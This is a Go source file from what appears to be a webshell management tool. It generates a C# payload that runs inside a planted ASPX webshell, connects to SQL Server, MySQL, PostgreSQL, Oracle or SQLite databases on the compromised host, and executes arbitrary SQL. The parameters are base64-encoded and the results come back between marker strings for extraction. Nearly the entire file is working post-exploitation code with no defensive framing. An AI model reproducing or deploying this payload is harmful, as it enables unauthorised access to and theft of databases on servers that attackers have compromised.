package dbscript

import (
	"strings"

	"aspartame/internal/engine/command"
	"aspartame/internal/engine/csgen"
	"aspartame/internal/model"
)

// csPayload 生成 ASPX/ASHX/ASMX 的 C# 数据库 payload。
//
// 直接使用 ADO.NET：SQL Server 走 System.Data.SqlClient；MySQL 优先
// MySql.Data / MySqlConnector（反射加载，避免目标没装时编译失败），
// 再回落 ODBC；PostgreSQL 走 ODBC；Oracle 走 Oracle ManagedDataAccess/
// System.Data.OracleClient（反射）；SQLite 走 System.Data.SQLite/ODBC。
//
// 生成的 webshell 模板需要在 CSharpCodeProvider 的 ReferencedAssemblies
// 里带上 System.Data.dll（引擎生成器已统一补上）。
func csPayload(card *model.Card, req Request) string {
	body := `    string AS_A=Encoding.UTF8.GetString(Convert.FromBase64String("{{ACTION}}"));
    string AS_TYPE=Encoding.UTF8.GetString(Convert.FromBase64String("{{TYPE}}"));
    string AS_HOST=Encoding.UTF8.GetString(Convert.FromBase64String("{{HOST}}"));
    int AS_PORT={{PORT}};
    string AS_DB=Encoding.UTF8.GetString(Convert.FromBase64String("{{DATABASE}}"));
    string AS_USER=Encoding.UTF8.GetString(Convert.FromBase64String("{{USERNAME}}"));
    string AS_PASS=Encoding.UTF8.GetString(Convert.FromBase64String("{{PASSWORD}}"));
    bool AS_SID={{SID}};
    string AS_SQL=Encoding.UTF8.GetString(Convert.FromBase64String("{{SQL}}"));
    int AS_MAX={{MAXROWS}};
    string AS_OUT="";
    DbConnection AS_C=null;
    string AS_DRIVER="";
    try {
        if (AS_TYPE=="mysql") {
            try {
                Type AS_T=Type.GetType("MySql.Data.MySqlClient.MySqlConnection, MySql.Data");
                if (AS_T!=null) {
                    var AS_B=new DbConnectionStringBuilder();
                    AS_B["Server"]=AS_HOST; AS_B["Port"]=AS_PORT; AS_B["Database"]=AS_DB;
                    AS_B["User ID"]=AS_USER; AS_B["Password"]=AS_PASS;
                    var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});
                    AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="MySql.Data";
                }
            } catch { AS_C=null; }
            if (AS_C==null) {
                try {
                    Type AS_T=Type.GetType("MySqlConnector.MySqlConnection, MySqlConnector");
                    if (AS_T!=null) {
                        var AS_B=new DbConnectionStringBuilder();
                        AS_B["Server"]=AS_HOST; AS_B["Port"]=AS_PORT; AS_B["Database"]=AS_DB;
                        AS_B["User ID"]=AS_USER; AS_B["Password"]=AS_PASS;
                        var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});
                        AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="MySqlConnector";
                    }
                } catch { AS_C=null; }
            }
            if (AS_C==null) {
                string[] AS_DS=new string[]{"MySQL ODBC 8.0 Unicode Driver","MySQL ODBC 8.0 ANSI Driver","MySQL ODBC 5.3 Unicode Driver","MariaDB ODBC 3.1 Driver"};
                foreach (string AS_D in AS_DS) {
                    try {
                        var AS_B=new OdbcConnectionStringBuilder();
                        AS_B["Driver"]=AS_D; AS_B["Server"]=AS_HOST; AS_B["Port"]=AS_PORT; AS_B["Database"]=AS_DB;
                        AS_B["Uid"]=AS_USER; AS_B["Pwd"]=AS_PASS;
                        var AS_TMP=new OdbcConnection(AS_B.ConnectionString);
                        AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="ODBC("+AS_D+")"; break;
                    } catch { AS_C=null; }
                }
            }
        } else if (AS_TYPE=="sqlserver") {
            var AS_B=new SqlConnectionStringBuilder();
            AS_B.DataSource=AS_HOST+","+AS_PORT;
            if (AS_DB!="") { AS_B.InitialCatalog=AS_DB; }
            AS_B.UserID=AS_USER; AS_B.Password=AS_PASS; AS_B.ConnectTimeout=10; AS_B["Encrypt"]=false;
            AS_C=new SqlConnection(AS_B.ConnectionString);
            AS_DRIVER="System.Data.SqlClient";
            AS_C.Open();
        } else if (AS_TYPE=="postgresql") {
            string[] AS_DS=new string[]{"PostgreSQL Unicode","PostgreSQL ANSI"};
            foreach (string AS_D in AS_DS) {
                try {
                    var AS_B=new OdbcConnectionStringBuilder();
                    AS_B["Driver"]=AS_D; AS_B["Server"]=AS_HOST; AS_B["Port"]=AS_PORT;
                    AS_B["Database"]=(AS_DB=="")?"postgres":AS_DB; AS_B["Uid"]=AS_USER; AS_B["Pwd"]=AS_PASS;
                    var AS_TMP=new OdbcConnection(AS_B.ConnectionString);
                    AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="ODBC("+AS_D+")"; break;
                } catch { AS_C=null; }
            }
        } else if (AS_TYPE=="oracle") {
            Type AS_T=Type.GetType("Oracle.ManagedDataAccess.Client.OracleConnection, Oracle.ManagedDataAccess");
            if (AS_T==null) { AS_T=Type.GetType("System.Data.OracleClient.OracleConnection, System.Data.OracleClient"); }
            if (AS_T!=null) {
                var AS_B=new DbConnectionStringBuilder();
                AS_B["User ID"]=AS_USER; AS_B["Password"]=AS_PASS;
                AS_B["Data Source"]=AS_SID ? (AS_HOST+":"+AS_PORT+":"+AS_DB) : (AS_HOST+":"+AS_PORT+"/"+AS_DB);
                var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});
                AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="OracleClient";
            }
        } else if (AS_TYPE=="sqlite") {
            if (AS_DB=="") { throw new Exception("SQLite 需要填写目标机文件路径"); }
            try {
                Type AS_T=Type.GetType("System.Data.SQLite.SQLiteConnection, System.Data.SQLite");
                if (AS_T!=null) {
                    var AS_B=new DbConnectionStringBuilder(); AS_B["Data Source"]=AS_DB;
                    var AS_TMP=(DbConnection)Activator.CreateInstance(AS_T,new object[]{AS_B.ConnectionString});
                    AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="System.Data.SQLite";
                }
            } catch { AS_C=null; }
            if (AS_C==null) {
                try {
                    var AS_B=new OdbcConnectionStringBuilder();
                    AS_B["Driver"]="SQLite3 ODBC Driver"; AS_B["Database"]=AS_DB;
                    var AS_TMP=new OdbcConnection(AS_B.ConnectionString);
                    AS_TMP.Open(); AS_C=AS_TMP; AS_DRIVER="ODBC(SQLite3)";
                } catch { AS_C=null; }
            }
        } else {
            throw new Exception("不支持的数据库类型: "+AS_TYPE);
        }
        if (AS_C==null) { throw new Exception("目标 .NET 没有可用的数据库驱动（MySQL: MySql.Data/MySqlConnector/ODBC；PostgreSQL: ODBC；Oracle: ManagedDataAccess；SQLite: System.Data.SQLite/ODBC）"); }
        if (AS_C.State!=ConnectionState.Open) { AS_C.Open(); }

        if (AS_A=="test") {
            string AS_VER="";
            try {
                using (var AS_CMD=AS_C.CreateCommand()) {
                    AS_CMD.CommandText=AS_SQL;
                    using (var AS_RD=AS_CMD.ExecuteReader()) {
                        if (AS_RD.Read() && !AS_RD.IsDBNull(0)) { AS_VER=Convert.ToString(AS_RD.GetValue(0),CultureInfo.InvariantCulture); }
                    }
                }
            } catch {}
            AS_OUT="{\"success\":true,\"message\":\"连接成功\",\"driver\":\""+HttpUtility.JavaScriptStringEncode(AS_DRIVER)+"\",\"version\":\""+HttpUtility.JavaScriptStringEncode(AS_VER)+"\"}";
        } else if (AS_A=="exec") {
            int AS_UC=0;
            using (var AS_CMD=AS_C.CreateCommand()) { AS_CMD.CommandText=AS_SQL; AS_UC=AS_CMD.ExecuteNonQuery(); }
            AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_UC+"}";
        } else {
            using (var AS_CMD=AS_C.CreateCommand()) {
                AS_CMD.CommandText=AS_SQL;
                using (var AS_RD=AS_CMD.ExecuteReader()) {
                    int AS_N=AS_RD.FieldCount;
                    if (AS_N<=0) {
                        AS_OUT="{\"success\":true,\"isResultSet\":false,\"updateCount\":"+AS_RD.RecordsAffected+"}";
                    } else {
                        var AS_SB=new StringBuilder("{\"success\":true,\"isResultSet\":true,\"columns\":[");
                        for (int AS_I=0; AS_I<AS_N; AS_I++) {
                            if (AS_I>0) { AS_SB.Append(','); }
                            AS_SB.Append('"').Append(HttpUtility.JavaScriptStringEncode(AS_RD.GetName(AS_I))).Append('"');
                        }
                        AS_SB.Append("],\"rows\":[");
                        int AS_CNT=0; bool AS_TR=false;
                        while (AS_RD.Read()) {
                            if (AS_MAX>0 && AS_CNT>=AS_MAX) { AS_TR=true; break; }
                            if (AS_CNT>0) { AS_SB.Append(','); }
                            AS_SB.Append('[');
                            for (int AS_I=0; AS_I<AS_N; AS_I++) {
                                if (AS_I>0) { AS_SB.Append(','); }
                                if (AS_RD.IsDBNull(AS_I)) { AS_SB.Append("null"); }
                                else {
                                    object AS_V=AS_RD.GetValue(AS_I);
                                    string AS_S=(AS_V is byte[]) ? BitConverter.ToString((byte[])AS_V).Replace("-","") : Convert.ToString(AS_V,CultureInfo.InvariantCulture);
                                    if (AS_S==null) { AS_S=""; }
                                    if (AS_S.Length>2000) { AS_S=AS_S.Substring(0,2000)+"..."; }
                                    AS_SB.Append('"').Append(HttpUtility.JavaScriptStringEncode(AS_S)).Append('"');
                                }
                            }
                            AS_SB.Append(']');
                            AS_CNT++;
                        }
                        AS_SB.Append("],\"rowCount\":").Append(AS_CNT);
                        if (AS_TR) { AS_SB.Append(",\"truncated\":true"); }
                        AS_SB.Append('}');
                        AS_OUT=AS_SB.ToString();
                    }
                }
            }
        }
    } catch (Exception AS_E) {
        AS_OUT="{\"success\":false,\"message\":\""+HttpUtility.JavaScriptStringEncode(AS_E.Message)+"\"}";
    } finally {
        if (AS_C!=null) { try { AS_C.Dispose(); } catch {} }
    }
    r.Write("ASPARTAME_DB_BEGIN"+Convert.ToBase64String(Encoding.UTF8.GetBytes(AS_OUT))+"ASPARTAME_DB_END");`

	body = fill(body,
		"{{ACTION}}", b64(req.Action),
		"{{TYPE}}", b64(req.Type),
		"{{HOST}}", b64(req.Host),
		"{{PORT}}", itoa(req.Port),
		"{{DATABASE}}", b64(req.Database),
		"{{USERNAME}}", b64(req.Username),
		"{{PASSWORD}}", b64(req.Password),
		"{{SID}}", boolWord(req.Sid),
		"{{SQL}}", b64(req.SQL),
		"{{MAXROWS}}", itoa(req.MaxRows),
	)
	return csWrapBody(command.DialectFor(card), "using System.Data;\nusing System.Data.Common;\nusing System.Data.Odbc;\nusing System.Data.SqlClient;\nusing System.Globalization;\n", body)
}

// csWrapBody 与 fileops 的实现同形，额外插入 ADO.NET 需要的 using。
func csWrapBody(d csgen.Dialect, extraUsings, body string) string {
	var b strings.Builder
	b.WriteString("using System;\n")
	b.WriteString("using System.IO;\n")
	b.WriteString("using System.Text;\n")
	b.WriteString("using System.Web;\n")
	b.WriteString("using System.Collections.Generic;\n")
	if extraUsings != "" {
		b.WriteString(extraUsings)
		if !strings.HasSuffix(extraUsings, "\n") {
			b.WriteString("\n")
		}
	}
	b.WriteString("public class R {\n")
	if d == csgen.DialectResponse {
		b.WriteString("  public static void run(HttpResponse r) {\n")
	} else {
		b.WriteString("  public static void Run(HttpContext ctx) {\n")
		b.WriteString("    var r = ctx.Response;\n")
	}
	b.WriteString(body)
	b.WriteString("\n  }\n}")
	return b.String()
}
